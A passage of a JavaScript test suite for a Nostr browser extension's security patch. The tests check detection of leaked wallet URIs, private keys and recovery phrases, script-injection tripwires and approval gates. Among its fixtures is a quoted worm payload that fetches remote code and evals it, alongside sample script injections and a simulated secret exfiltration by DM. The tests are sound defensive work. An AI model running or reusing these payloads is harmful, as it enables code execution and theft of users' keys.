'use strict';

// Regression and hardening tests for the v1.20.2 emergency security patch defending
// Sidecar users against compromised Nostr web clients (modeled on PrimalHQ/primal-web-app#253).

const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');

const ROOT = path.join(__dirname, '..');
const bgSrc = fs.readFileSync(path.join(ROOT, 'background.js'), 'utf8');
const promptSrc = fs.readFileSync(path.join(ROOT, 'prompt.js'), 'utf8');
const panelSrc = fs.readFileSync(path.join(ROOT, 'sidepanel.js'), 'utf8');
const providerSrc = fs.readFileSync(path.join(ROOT, 'nostr-provider.js'), 'utf8');

function loadModule(relPath, extraGlobals = {}) {
  const ctx = {
    console,
    URL,
    Date,
    Math,
    JSON,
    Set,
    Map,
    Array,
    Object,
    String,
    Number,
    Boolean,
    RegExp,
    Error,
    Promise,
    Uint8Array,
    TextDecoder,
    TextEncoder,
    ...extraGlobals,
  };
  ctx.self = ctx;
  ctx.globalThis = ctx;
  vm.createContext(ctx);
  // Every page and the worker load seed-words.js first; both secret checks ask it.
  for (const f of ['seed-words.js', relPath]) vm.runInContext(fs.readFileSync(path.join(ROOT, f), 'utf8'), ctx, { filename: f });
  return ctx;
}

function extractFn(src, name) {
  const re = new RegExp(`(?:async\\s+)?function\\s+${name}\\s*\\(`);
  const m = re.exec(src);
  assert.ok(m, `could not locate function ${name}`);
  let i = src.indexOf('{', m.index);
  let depth = 0;
  for (; i < src.length; i++) {
    if (src[i] === '{') depth++;
    else if (src[i] === '}') {
      depth--;
      if (depth === 0) return src.slice(m.index, i + 1);
    }
  }
  throw new Error(`unclosed function ${name}`);
}

// BOLT11 test builder (same encoding as test/payment-approval-details.test.js)
const CHARSET = 'qpzry9x8gf2tvdw0s3jn54khce6mua7l';
function bytesToWords(bytes) {
  const words = [];
  let acc = 0, bits = 0;
  for (const b of bytes) {
    acc = (acc << 8) | b;
    bits += 8;
    while (bits >= 5) { bits -= 5; words.push((acc >>> bits) & 31); }
  }
  if (bits > 0) words.push((acc << (5 - bits)) & 31);
  return words;
}
function encodeTag(tag, words) {
  return [tag, (words.length >> 5) & 31, words.length & 31, ...words];
}
function makeInvoice({ hrp = 'lnbc210n', tags = [] } = {}) {
  const data = [1, 0, 0, 0, 0, 0, 0];
  for (const [tag, bytes] of tags) data.push(...encodeTag(tag, bytesToWords(bytes)));
  for (let i = 0; i < 104 + 6; i++) data.push(0);
  return hrp + '1' + data.map((w) => CHARSET[w]).join('');
}

function makeChromeStorage() {
  const local = {};
  const session = {};
  const mk = (bag) => ({
    get(keys, cb) {
      const out = {};
      const list = Array.isArray(keys) ? keys : typeof keys === 'string' ? [keys] : Object.keys(bag);
      for (const k of list) if (k in bag) out[k] = bag[k];
      if (cb) cb(out);
      return Promise.resolve(out);
    },
    set(obj, cb) {
      Object.assign(bag, obj);
      if (cb) cb();
      return Promise.resolve();
    },
    remove(keys, cb) {
      for (const k of [].concat(keys)) delete bag[k];
      if (cb) cb();
      return Promise.resolve();
    },
  });
  return { local, session, chrome: { storage: { local: mk(local), session: mk(session) } } };
}

const ALICE = 'a'.repeat(64);
const BOB = 'b'.repeat(64);
const ATTACKER = 'c'.repeat(64);
const NWC_URI = 'nostr+walletconnect://' + 'd'.repeat(64) + '?relay=wss://relay.getalby.com/v1&secret=' + 'e'.repeat(64);
const BUNKER_URI = 'bunker://' + 'f'.repeat(64) + '?relay=wss://relay.nsec.app&secret=topsecret';
const FAKE_NSEC = 'nsec1' + 'q'.repeat(58);
const WALLET_WITH_NSEC = 'nostr+walletconnect://' + 'd'.repeat(64) + '?relay=wss://relay.example&secret=' + FAKE_NSEC;
const FAKE_NCRYPTSEC = 'ncryptsec1' + 'p'.repeat(50);

// ============================================================================
// 1. Secret detection (sealed-summary.js & signing-policy.js)
// ============================================================================

const plain = (v) => (v == null ? v : JSON.parse(JSON.stringify(v)));

test('1a. findEmbeddedSecret detects wallet, signer, and private-key secrets inside prose and JSON without returning raw secret', () => {
  const sealed = loadModule('sealed-summary.js').SidecarSealedSummary;
  const policy = loadModule('signing-policy.js').SidecarSigningPolicy;

  for (const mod of [sealed, policy]) {
    const cases = [
      [NWC_URI, 'wallet'],
      ['{"nwc":["' + NWC_URI + '"]}', 'wallet'],
      ['{"uri":"nostr+walletconnect:\\/\\/' + 'd'.repeat(64) + '?secret=123"}', 'wallet'],
      ['prefix nostrwalletconnect://' + 'd'.repeat(64) + '?secret=abc suffix', 'wallet'],
      // The connection's own keys written as npub1… and nsec1…: still a wallet connection.
      [WALLET_WITH_NSEC, 'wallet'],
      [JSON.stringify({ nwc: WALLET_WITH_NSEC + '&lud16=a@example.com' }), 'wallet'],
      ['{"uri":"' + WALLET_WITH_NSEC.replace(/\//g, '\\/') + '"}', 'wallet'],
      ['nostr+walletconnect://npub1' + 'q'.repeat(58) + '?secret=' + FAKE_NSEC, 'wallet'],
      // An nsec1… anywhere else is a private key, with a connection beside it or not.
      [WALLET_WITH_NSEC + ' ' + FAKE_NSEC, 'private-key'],
      [JSON.stringify({ secret: FAKE_NSEC, nwc: NWC_URI }), 'private-key'],
      [BUNKER_URI + '&secret=' + FAKE_NSEC, 'private-key'],
      ['{"remote":"' + BUNKER_URI + '"}', 'signer'],
      ['my key is ' + FAKE_NSEC + ' please keep safe', 'private-key'],
      ['backup: ["' + FAKE_NCRYPTSEC + '"]', 'private-key'],
    ];
    for (const [input, expectedKind] of cases) {
      const hit = plain(mod.findEmbeddedSecret(input));
      assert.deepEqual(hit, { kind: expectedKind }, `failed for ${expectedKind}`);
      assert.deepEqual(Object.keys(hit), ['kind'], 'must never include raw secret fields');
    }

    assert.equal(mod.findEmbeddedSecret('gm nostr!'), null);
    assert.equal(mod.findEmbeddedSecret('npub1' + 'q'.repeat(58)), null);
    assert.equal(mod.findEmbeddedSecret('nsec1short'), null);
    assert.equal(mod.findEmbeddedSecret(''), null);
    assert.equal(mod.findEmbeddedSecret(null), null);
  }

  // Naming a scheme in prose is not a secret: only a URI carrying its 64-hex pubkey is.
  const prose = 'if a site decrypts an NWC wallet URI, bunker:// signer link, or nsec/ncryptsec, '
    + 'or a nostr+walletconnect:// string, Sidecar stops.';
  for (const mod of [sealed, policy]) {
    assert.equal(mod.findEmbeddedSecret(prose), null, 'bare schemes in prose are not secrets');
    assert.equal(mod.findEmbeddedSecret('bunker://not-a-key?relay=wss://r.example'), null, 'no pubkey, no secret');
    assert.deepEqual(plain(mod.findEmbeddedSecret(prose + ' ' + BUNKER_URI)), { kind: 'signer' }, 'a real URI beside the prose still trips');
  }
  // A note about these schemes, and a repost of it, sign without the secret warning.
  const note = { kind: 1, tags: [], content: prose };
  assert.equal(policy.checkSuspiciousSignEvent(note, {}), null, 'kind 1 note naming the schemes');
  assert.equal(policy.checkSuspiciousSignEvent({ kind: 6, tags: [['e', 'a'.repeat(64)]], content: JSON.stringify(note) }, {}), null, 'kind 6 repost of it');
  assert.deepEqual(
    plain(policy.checkSuspiciousSignEvent({ kind: 6, tags: [], content: JSON.stringify({ kind: 1, content: 'leaked ' + NWC_URI }) }, {})),
    { type: 'secret-leak', secretKind: 'wallet', kind: 6 },
    'a repost carrying a real NWC URI still trips'
  );

  // SidecarSealedSummary.describe must mask embedded secrets inside JSON/prose.
  assert.deepEqual(plain(sealed.describe('{"nwc":"' + NWC_URI + '"}')), { kind: 'wallet' });
  assert.deepEqual(plain(sealed.describe('here is ' + FAKE_NSEC)), { kind: 'private-key' });
});

// ============================================================================
// 4 & 5. Suspicious signEvent tripwire + sensitive kind:30078 (signing-policy.js)
// ============================================================================

test('4a. checkSuspiciousSignEvent catches Primal #253 worm payload and script injections', () => {
  const policy = loadModule('signing-policy.js').SidecarSigningPolicy;

  const primalWorm = {
    kind: 1,
    content: "gm x58593-abc javascript:fetch('//blossom.primal.net/deadbeef').then(r=>r.text()).then(t=>eval(t))//HTTPs://player.twitch.tv/abc",
    tags: [],
  };
  assert.deepEqual(plain(policy.checkSuspiciousSignEvent(primalWorm)), { type: 'script-injection', kind: 1 });

  for (const kind of [1, 1111, 30023, 30024]) {
    assert.deepEqual(
      plain(policy.checkSuspiciousSignEvent({ kind, content: 'hello <script>alert(1)</script>' })),
      { type: 'script-injection', kind }
    );
    assert.deepEqual(
      plain(policy.checkSuspiciousSignEvent({ kind, content: 'click javascript:window.top.nostr.signEvent()' })),
      { type: 'script-injection', kind }
    );
  }

  // Benign notes remain clean.
  assert.equal(policy.checkSuspiciousSignEvent({ kind: 1, content: 'gm! learning about javascript: URLs today' }), null);
  assert.equal(policy.checkSuspiciousSignEvent({ kind: 1, content: 'Check out https://primal.net/p/alice' }), null);
});

test('4b. checkSuspiciousSignEvent flags embedded secrets in content or sealedPlaintext except self-encrypted kind:30078', () => {
  const policy = loadModule('signing-policy.js').SidecarSigningPolicy;

  // Kind 1 with raw secret -> ALWAYS triggers.
  assert.deepEqual(
    plain(policy.checkSuspiciousSignEvent({ kind: 1, content: 'oops ' + NWC_URI })),
    { type: 'secret-leak', secretKind: 'wallet', kind: 1 }
  );

  // Kind 4 DM exfil to attacker (ciphertext in content, raw secret in sealedPlaintext) -> ALWAYS triggers.
  assert.deepEqual(
    plain(policy.checkSuspiciousSignEvent(
      { kind: 4, content: 'ciphertext?iv=abc', tags: [['p', ATTACKER]] },
      { sealedPlaintext: JSON.stringify({ nwc: NWC_URI }), sealedToSelf: false, activePubkey: ALICE }
    )),
    { type: 'secret-leak', secretKind: 'wallet', kind: 4 }
  );

  // Kind 4 DM to self with secret still triggers (only kind:30078 encrypted to self is exempt).
  assert.deepEqual(
    plain(policy.checkSuspiciousSignEvent(
      { kind: 4, content: 'ciphertext?iv=abc', tags: [['p', ALICE]] },
      { sealedPlaintext: NWC_URI, sealedToSelf: true, activePubkey: ALICE }
    )),
    { type: 'secret-leak', secretKind: 'wallet', kind: 4 }
  );

  // Kind 30078 encrypted to self -> exempt.
  assert.equal(
    policy.checkSuspiciousSignEvent(
      { kind: 30078, content: 'ciphertext?iv=abc', tags: [['d', 'app-settings']] },
      { sealedPlaintext: JSON.stringify({ nwc: NWC_URI }), sealedToSelf: true, activePubkey: ALICE }
    ),
    null
  );

  // Kind 30078 with UNENCRYPTED secret in content -> triggers!
  assert.deepEqual(
    plain(policy.checkSuspiciousSignEvent(
      { kind: 30078, content: JSON.stringify({ nwc: NWC_URI }), tags: [['d', 'app-settings']] },
      { activePubkey: ALICE }
    )),
    { type: 'secret-leak', secretKind: 'wallet', kind: 30078 }
  );

  // Kind 30078 encrypted to a DIFFERENT pubkey -> triggers!
  assert.deepEqual(
    plain(policy.checkSuspiciousSignEvent(
      { kind: 30078, content: 'ciphertext?iv=abc', tags: [['d', 'app-settings']] },
      { sealedPlaintext: NWC_URI, sealedToSelf: false, activePubkey: ALICE }
    )),
    { type: 'secret-leak', secretKind: 'wallet', kind: 30078 }
  );
});

test('4c. evaluateAutoAllow overrides EVERY silent allow path when suspicious is set', () => {
  const policy = loadModule('signing-policy.js').SidecarSigningPolicy;
  const res = plain(policy.evaluateAutoAllow({
    hostAuthorized: true,
    destructive: null,
    suspicious: { type: 'script-injection', kind: 1 },
    sharedIdentity: false,
    isRelayAuth: false,
    appDataExempt: true,
    sharedHost: true,
    zapAutoEligible: true,
    kindGrantHas: true,
    coalesced: true,
    decryptCoalesced: true,
    pubkeyCoalesced: true,
    relaxActive: true,
    status: 'allow',
  }));
  assert.deepEqual(res, {
    relayAuthAutoAllow: false,
    appDataAutoAllow: false,
    zapAutoSign: false,
    kindGrantActive: false,
    needApproval: true,
  });
});

test('5a. isSensitiveAppDataEvent detects Primal #253 get_app_subsettings_nwc and wallet/credential kind:30078', () => {
  const policy = loadModule('signing-policy.js').SidecarSigningPolicy;

  assert.equal(policy.isSensitiveAppDataEvent({
    kind: 30078,
    tags: [['d', 'get_app_subsettings_nwc']],
    content: '',
  }), true);
  assert.equal(policy.isSensitiveAppDataEvent({
    kind: 30078,
    tags: [['d', 'primal-app']],
    content: '{"subkey":"user-nwc-v1"}',
  }), true);
  assert.equal(policy.isSensitiveAppDataEvent({
    kind: 30078,
    tags: [['d', 'wallet_settings']],
    content: '{}',
  }), true);
  assert.equal(policy.isSensitiveAppDataEvent({
    kind: 30078,
    tags: [['d', 'bunker-config']],
    content: '{}',
  }), true);

  // Ordinary app-data syncs remain unaffected.
  assert.equal(policy.isSensitiveAppDataEvent({
    kind: 30078,
    tags: [['d', 'ui-preferences']],
    content: '{"theme":"dark","mutedWords":[]}',
  }), false);
  assert.equal(policy.isSensitiveAppDataEvent({
    kind: 1,
    tags: [['d', 'get_app_subsettings_nwc']],
    content: 'wallet secret',
  }), false);
});

// ============================================================================
// 1b & 4d & 5b. Full handleNostrRpc + decrypt coalescing harness
// ============================================================================

function makeNostrRpcHarness(overrides = {}) {
  const policy = loadModule('signing-policy.js').SidecarSigningPolicy;
  const prompts = [];
  const decryptResults = overrides.decryptResults || {};
  const permLevel = overrides.permLevel || 'trusted';
  const permStatus = permLevel === 'trusted' ? 'allow' : permLevel === 'blocked' ? 'reject' : 'ask';
  // loggedIn: false is a site this account never logged into (no binding, not authorized).
  const loggedIn = overrides.loggedIn !== false;
  const authorizedAccounts = overrides.authorizedAccounts || (loggedIn ? [ALICE] : []);
  let relaxActive = !!overrides.relaxActive;
  let kindGrantHas = !!overrides.kindGrantHas;
  const kindGrantsSaved = [];
  const relaxGrantsSaved = [];
  const permWrites = [];
  let promptReplyIndex = 0;
  const promptReplies = overrides.promptReplies || [{ action: 'once' }];

  const sealedMap = new Map();
  const contentGrants = new Map();
  const decryptGrants = new Map();
  const pubkeyGrants = new Map();
  const queue = [];
  const store = {};

  const ctx = {
    console, Date, Math, JSON, Set, Map, Array, Object, String, Number, Boolean, RegExp, Error, Promise,
    TextEncoder, Uint8Array, crypto: globalThis.crypto,
    SECRET_RELEASE_KEY: 'sidecar_secret_releases',
    SECRET_RELEASE_PER_PAIR: 16,
    SECRET_RELEASE_PAIRS: 256,
    SECRET_RELEASE_WALLET: bgSrc.match(/const SECRET_RELEASE_WALLET = '([^']+)'/)[1],
    secretReleasesAsking: new Map(),
    POLICY: policy,
    COALESCE_KINDS: new Set([30078]),
    DECRYPT_METHODS: new Set(['nip04.decrypt', 'nip44.decrypt']),
    SEAL_METHODS: new Set(['nip04.encrypt', 'nip44.encrypt']),
    SEAL_MAX: 32,
    SEAL_MAX_CHARS: 16384,
    SEAL_TTL_MS: 60000,
    SEAL_SWEEP_ALARM: 'sweep',
    sealedText: sealedMap,
    sealKey: (h, p, c) => h + '|' + p + '|' + c,
    sweepSealed() {},
    armSealSweep() {},
    queue,
    chrome: { runtime: { sendMessage: () => Promise.resolve() } },
    self: {
      NostrTools: {
        nip19: {
          npubEncode: (pk) => 'npub1' + pk.slice(0, 12),
          decode: (n) => ({ type: 'nsec', data: n }),
        },
        getPublicKey: (n) => (overrides.nsecOwners || {})[n] || ATTACKER,
      },
    },
    SidecarSeasons: { resolve: () => '' },
    resolveSettings: () => ({ autoLockMinutes: 15 }),
    sget: async (k) => (k === 'sidecar_settings'
      ? { sidecar_settings: overrides.settings || {} }
      : { [k]: store[k] === undefined ? undefined : JSON.parse(JSON.stringify(store[k])) }),
    sset: async (obj) => { for (const k of Object.keys(obj)) store[k] = JSON.parse(JSON.stringify(obj[k])); },
    KS: {
      ensureLoaded: async () => {},
      isInitialized: async () => true,
      getActivePubkey: async () => ALICE,
      hasAccount: async (pk) => pk === ALICE || pk === BOB,
      isLocked: () => false,
      getState: async () => ({ accounts: [{ pubkey: ALICE, name: 'Alice' }, { pubkey: BOB, name: 'Bob' }] }),
      getPrivkey: async () => new Uint8Array(32),
    },
    PERMS: {
      getPermissionStatus: async () => permStatus,
      getLevel: async () => permLevel,
      setLevel: async (pk, host, lvl) => { permWrites.push({ pk, host, lvl }); },
    },
    RELAX: {
      neverRelaxes: () => false,
      has: async () => relaxActive,
      grant: async (host, pk, ms) => { relaxGrantsSaved.push({ host, pk, ms }); },
      revokeForHost: async () => {},
      revokeOtherAccounts: async () => {},
      DEFAULT_MS: 30 * 60000,
    },
    KINDS: {
      isGrantableKind: (k) => k === 1 || k === 30078,
      dTagOf: (ev) => {
        const d = Array.isArray(ev && ev.tags) ? ev.tags.find((t) => t[0] === 'd') : null;
        return d ? d[1] : null;
      },
      has: async () => kindGrantHas,
      grant: async (host, pk, k, d) => { kindGrantsSaved.push({ host, pk, k, d }); },
      matchTargets: () => [],
    },
    BASELINE: { isTracked: () => false, check: async () => null, record: async () => {} },
    ZAPREQ: { record: async () => {} },
    SIGNER: {
      needsPrivateKey: (m) => m !== 'getPublicKey' && m !== 'getRelays',
      perform: async (method, params) => {
        if (method === 'nip04.decrypt' || method === 'nip44.decrypt') {
          return decryptResults[params.ciphertext] != null ? decryptResults[params.ciphertext] : 'hello peer';
        }
        if (method === 'nip04.encrypt' || method === 'nip44.encrypt') {
          return 'ct:' + (params.pubkey || '') + ':' + (params.plaintext || '').slice(0, 12);
        }
        if (method === 'signEvent') {
          return { ...params.event, id: '1'.repeat(64), sig: '2'.repeat(128) };
        }
        return ALICE;
      },
    },
    normalizeSignEventParams: (p) => ({ event: p.event }),
    describeSignEventShape: () => ({}),
    isNip42AuthEvent: () => false,
    getSiteAccount: async () => (loggedIn ? ALICE : null),
    resolveSiteAccount: async () => ALICE,
    setSiteAccount: async () => {},
    pairSiteIfUnpaired: async () => {},
    clearSiteAccount: async () => {},
    getAuthorizedAccounts: async () => authorizedAccounts,
    addAuthorizedAccount: async () => {},
    isAlwaysActiveHost: async () => false,
    hasContentGrant: (h, pk, k) => contentGrants.has(h + '|' + pk + '|' + k),
    grantContent: (h, pk, k) => { contentGrants.set(h + '|' + pk + '|' + k, Date.now()); },
    hasDecryptGrant: (h, pk) => decryptGrants.has(h + '|' + pk),
    grantDecrypt: (h, pk) => { decryptGrants.set(h + '|' + pk, Date.now()); },
    hasPubkeyGrant: (h, pk) => pubkeyGrants.has(h + '|' + pk),
    grantPubkey: (h, pk) => { pubkeyGrants.set(h + '|' + pk, Date.now()); },
    autoZapMaySign: async () => false,
    shouldNudgeTrust: async () => false,
    graduatedOfferFor: async () => null,
    approveCount: async () => 0,
    recordApprovalTally: async () => {},
    clearApproveCount: async () => {},
    kindGrantWanted: (d) => !!(d && d.alwaysKind),
    relaxPerAccount: async () => false,
    syncRelaxBadge() {},
    bumpAutoLock() {},
    rememberSignedRelayList: async () => {},
    relaysForAccount: async () => ({}),
    logActivity() {},
    dlog() {},
    rejectionError: () => new Error('User rejected'),
    driveDisplay() {},
    broadcastQueue() {},
    BASELINE: { isTracked: () => false, check: async () => null },
    SidecarBaseline: { isTracked: () => false, check: async () => null },
    SidecarSigningPolicy: policy,
    openPrompt: async (payload) => {
      if (payload && (payload.suspicious || payload.secretWarning || payload.sensitiveAppData)) {
        payload.canKindGrant = false;
        payload.graduatedOffer = null;
        payload.relaxHint = false;
        if (payload.suspicious || payload.secretWarning) payload.nudgeTrust = false;
      }
      prompts.push(payload);
      const reply = promptReplies[Math.min(promptReplyIndex++, promptReplies.length - 1)];
      if (overrides.promptGate) await overrides.promptGate;
      return Object.assign({}, reply);
    },
  };
  vm.createContext(ctx);
  vm.runInContext([
    extractFn(bgSrc, 'rememberSealed'),
    extractFn(bgSrc, 'recallSealedInfo'),
    extractFn(bgSrc, 'recallSealed'),
    extractFn(bgSrc, 'isBatchableEntry'),
    extractFn(bgSrc, 'flushDecryptSiblings'),
    extractFn(bgSrc, 'accountLabel'),
    extractFn(bgSrc, 'secretFingerprint'),
    extractFn(bgSrc, 'secretReleaseMap'),
    extractFn(bgSrc, 'hasSecretRelease'),
    extractFn(bgSrc, 'rememberSecretRelease'),
    extractFn(bgSrc, 'forgetSecretReleases'),
    extractFn(bgSrc, 'handleNostrRpc'),
  ].join('\n'), ctx);

  async function rpc(method, params, host = 'primal.net') {
    return new Promise((resolve) => {
      ctx.handleNostrRpc(method, params, host, resolve, 1, { inView: true, tabId: 1 });
    });
  }

  return {
    ctx,
    rpc,
    prompts,
    decryptGrants,
    contentGrants,
    kindGrantsSaved,
    relaxGrantsSaved,
    permWrites,
    queue,
    store,
  };
}

test('1a2. whosePrivateKey says whose key a text holds, and never repeats it', () => {
  const { whosePrivateKey } = loadModule('signing-policy.js').SidecarSigningPolicy;
  const key = (c) => 'nsec1' + c.repeat(58);
  const keys = { [key('q')]: ALICE, [key('p')]: ATTACKER };
  const whose = (text) => plain(whosePrivateKey(text, (n) => { if (!keys[n]) throw new Error('bad checksum'); return keys[n]; }, [ALICE, BOB]));
  assert.deepEqual(whose('mine: ' + key('q')), { own: ALICE, whose: 'own' });
  assert.deepEqual(whose(key('q').toUpperCase()), { own: ALICE, whose: 'own' });
  assert.deepEqual(whose(JSON.stringify([key('p'), key('q')])), { own: ALICE, whose: 'own' }, 'second of two');
  assert.deepEqual(whose(WALLET_WITH_NSEC), { own: ALICE, whose: 'own' }, 'even inside a wallet connection');
  assert.deepEqual(whose(key('p')), { own: '', whose: 'other' });
  assert.deepEqual(whose(FAKE_NCRYPTSEC), { own: '', whose: 'locked' });
  // Nothing is claimed about a key that could not be read.
  for (const text of [key('z'), key('p') + ' ' + key('z'), key('p') + ' ' + FAKE_NCRYPTSEC, 'gm', '', null]) assert.deepEqual(whose(text), { own: '', whose: '' }, String(text));
});

test('1a3. a long hostile text is checked quickly', () => {
  const policy = loadModule('signing-policy.js').SidecarSigningPolicy;
  const text = ('nostr+walletconnect://' + 'd'.repeat(64) + '?a=').repeat(12000) + FAKE_NSEC;
  const t0 = Date.now();
  assert.equal(policy.findEmbeddedSecret(text).kind, 'private-key');
  assert.ok(Date.now() - t0 < 1500, (Date.now() - t0) + ' ms');
});

test('1b. self-decrypt is NEVER coalesced after peer decrypt burst, and post-decrypt secret gate blocks raw secret leak', async () => {
  const nwcBlob = JSON.stringify({ uri: NWC_URI });
  // Case 1: Ask-tier host with active decrypt-burst grant from reading Bob's DMs.
  const h = makeNostrRpcHarness({
    loggedIn: false,
    permLevel: 'ask',
    decryptResults: {
      'ct-peer': 'hey alice!',
      'ct-nwc': nwcBlob,
    },
    promptReplies: [{ action: 'once' }, { action: 'reject' }],
  });
  h.ctx.grantDecrypt('primal.net', ALICE);

  // Peer decrypt (Bob) coalesces without prompt.
  const peerRes = await h.rpc('nip04.decrypt', { pubkey: BOB, ciphertext: 'ct-peer' });
  assert.equal(peerRes.ok, true);
  assert.equal(peerRes.result, 'hey alice!');
  assert.equal(h.prompts.length, 0);

  // Self-decrypt (Alice -> Alice) must NOT coalesce (prompt #1), AND after decryption
  // reveals an NWC URI it MUST open the post-decrypt secret gate (prompt #2).
  // Rejecting prompt #2 MUST throw and NEVER leak the NWC URI.
  const selfRes = await h.rpc('nip04.decrypt', { pubkey: ALICE, ciphertext: 'ct-nwc' });
  assert.equal(selfRes.ok, false);
  assert.equal(h.prompts.length, 2);
  assert.equal(h.prompts[0].secretWarning, null, 'first prompt is normal pre-decrypt ask');
  assert.deepEqual(JSON.parse(JSON.stringify(h.prompts[1].secretWarning)), { direction: 'read-wallet', kind: 'wallet' });
  assert.equal(
    JSON.stringify(h.prompts[1]).includes(NWC_URI),
    false,
    'post-decrypt prompt payload must never contain the raw secret'
  );
  assert.equal(
    JSON.stringify(selfRes).includes(NWC_URI),
    false,
    'rejected response must never leak decrypted plaintext'
  );
});

test('1c. post-decrypt secret gate overrides Trusted site and returns plaintext only when user confirms', async () => {
  const nwcBlob = JSON.stringify({ wallets: [NWC_URI] });
  const hReject = makeNostrRpcHarness({
    loggedIn: false,
    permLevel: 'trusted',
    relaxActive: true,
    decryptResults: { 'ct-nwc': nwcBlob },
    promptReplies: [{ action: 'reject' }],
  });
  const rejected = await hReject.rpc('nip04.decrypt', { pubkey: ALICE, ciphertext: 'ct-nwc' });
  assert.equal(rejected.ok, false);
  assert.equal(hReject.prompts.length, 1);
  assert.deepEqual(JSON.parse(JSON.stringify(hReject.prompts[0].secretWarning)), { direction: 'read-wallet', kind: 'wallet' });

  const hAllow = makeNostrRpcHarness({
    loggedIn: false,
    permLevel: 'trusted',
    decryptResults: { 'ct-nwc': nwcBlob },
    promptReplies: [{ action: 'once' }],
  });
  const allowed = await hAllow.rpc('nip04.decrypt', { pubkey: ALICE, ciphertext: 'ct-nwc' });
  assert.equal(allowed.ok, true);
  assert.equal(allowed.result, nwcBlob);
  assert.equal(hAllow.prompts.length, 1);
  assert.deepEqual(JSON.parse(JSON.stringify(hAllow.prompts[0].secretWarning)), { direction: 'read-wallet', kind: 'wallet' });
});

// ============================================================================
// 1f. The decrypt gate asks once per secret, site and account
// ============================================================================

test('1f. your own wallet: one calm card per site, a site’s first request included; keys, signers and peers are asked about one by one', async () => {
  const NSEC = 'nsec1' + 'q'.repeat(58);
  const BUNKER = 'bunker://' + 'c'.repeat(64) + '?relay=wss://relay.example';
  const OTHER = 'nostr+walletconnect://' + 'f'.repeat(64) + '?relay=wss://relay.example&secret=' + '9'.repeat(64);
  const backups = { 'ct-wwz': JSON.stringify({ nwc: NWC_URI }), 'ct-amethyst': NWC_URI, 'ct-other': OTHER, 'ct-nsec': NSEC, 'ct-bunker': BUNKER };

  // A login checking three different wallet backups at once: one calm card, which every read waits on.
  let open;
  const gate = new Promise((r) => { open = r; });
  const h = makeNostrRpcHarness({
    permLevel: 'trusted',
    relaxActive: true,
    decryptResults: backups,
    promptReplies: [{ action: 'once' }, { action: 'reject' }],
    promptGate: gate,
  });
  const reads = ['ct-wwz', 'ct-amethyst', 'ct-other'].map((ct) => h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: ct }));
  await new Promise((r) => setTimeout(r, 20));
  open();
  const results = await Promise.all(reads);
  assert.deepEqual(results.map((r) => r.ok), [true, true, true]);
  assert.equal(results[2].result, OTHER);
  assert.equal(h.prompts.length, 1, 'one card for the whole login');
  assert.deepEqual(JSON.parse(JSON.stringify(h.prompts[0].secretWarning)), { direction: 'read-wallet', kind: 'wallet' });
  assert.equal(h.prompts[0].nudgeTrust, false);
  assert.equal(h.prompts[0].relaxEligible, false);
  assert.equal(JSON.stringify(h.prompts[0]).includes(NWC_URI), false, 'the card never carries the secret');

  // Allowed: the site reads your wallets from then on without a card, a new one included.
  assert.equal((await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-wwz' })).ok, true);
  assert.equal(h.prompts.length, 1);

  // A private key or signer link is still asked about on the same site, each on a card of its own.
  assert.equal((await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-nsec' })).ok, false);
  assert.equal((await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-bunker' })).ok, false);
  assert.deepEqual(h.prompts.slice(1).map((x) => JSON.parse(JSON.stringify(x.secretWarning))),
    [{ direction: 'read-secret', kind: 'private-key', whose: 'other' }, { direction: 'read-secret', kind: 'signer', whose: '' }]);

  // So does a wallet someone else encrypted to you.
  assert.equal((await h.rpc('nip44.decrypt', { pubkey: BOB, ciphertext: 'ct-amethyst' })).ok, false);
  assert.equal(h.prompts[3].secretWarning.direction, 'read-secret');

  // A page still signed in from elsewhere can start with this read: the same calm card, and a
  // refusal gives it nothing.
  const stranger = makeNostrRpcHarness({ loggedIn: false, permLevel: 'trusted', decryptResults: backups, promptReplies: [{ action: 'reject' }] });
  const r = await stranger.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-wwz' });
  assert.equal(r.ok, false);
  assert.equal(JSON.stringify(r).includes(NWC_URI), false);
  assert.deepEqual(JSON.parse(JSON.stringify(stranger.prompts[0].secretWarning)), { direction: 'read-wallet', kind: 'wallet' });
  assert.equal(stranger.prompts.length, 1);
  // Its first read of a private key, or of a wallet from someone else, is asked about too.
  for (const [pubkey, ciphertext, kind] of [[ALICE, 'ct-nsec', 'private-key'], [ALICE, 'ct-bunker', 'signer'], [BOB, 'ct-wwz', 'wallet']]) {
    const s = makeNostrRpcHarness({ loggedIn: false, permLevel: 'trusted', decryptResults: backups, promptReplies: [{ action: 'reject' }] });
    assert.equal((await s.rpc('nip44.decrypt', { pubkey, ciphertext })).ok, false);
    assert.deepEqual(JSON.parse(JSON.stringify(s.prompts[0].secretWarning)), { direction: 'read-secret', kind, whose: kind === 'private-key' ? 'other' : '' });
  }

  // Refusing the calm card returns nothing and asks again next time.
  const refused = makeNostrRpcHarness({ permLevel: 'trusted', decryptResults: backups, promptReplies: [{ action: 'reject' }] });
  const no = await refused.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-wwz' });
  assert.equal(no.ok, false);
  assert.equal(JSON.stringify(no).includes(NWC_URI), false);
  await refused.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-wwz' });
  assert.equal(refused.prompts.length, 2);
});

test('1g. your own recovery phrase: a calm card of its own, whose Allow covers that phrase and nothing else', async () => {
  const PHRASE = 'legal winner thank year wave sausage worth useful legal winner thank yellow';
  const SECOND = 'letter advice cage absurd amount doctor acoustic avoid letter advice cage above';
  const backups = { 'ct-seed': JSON.stringify({ mnemonic: PHRASE }), 'ct-second': SECOND, 'ct-both': JSON.stringify({ mnemonic: SECOND, nwc: NWC_URI }), 'ct-nwc': NWC_URI };
  const read = (h, ciphertext, pubkey = ALICE) => h.rpc('nip44.decrypt', { pubkey, ciphertext });
  const card = (h, i) => JSON.parse(JSON.stringify(h.prompts[i].secretWarning));

  // Trust, a burst grant and a relaxed site all used to hand it over with no card.
  const h = makeNostrRpcHarness({ permLevel: 'trusted', relaxActive: true, decryptResults: backups, promptReplies: [{ action: 'reject' }, { action: 'once' }, { action: 'reject' }] });
  const no = await read(h, 'ct-seed');
  assert.equal(no.ok, false);
  assert.equal(JSON.stringify(no).includes('sausage'), false);
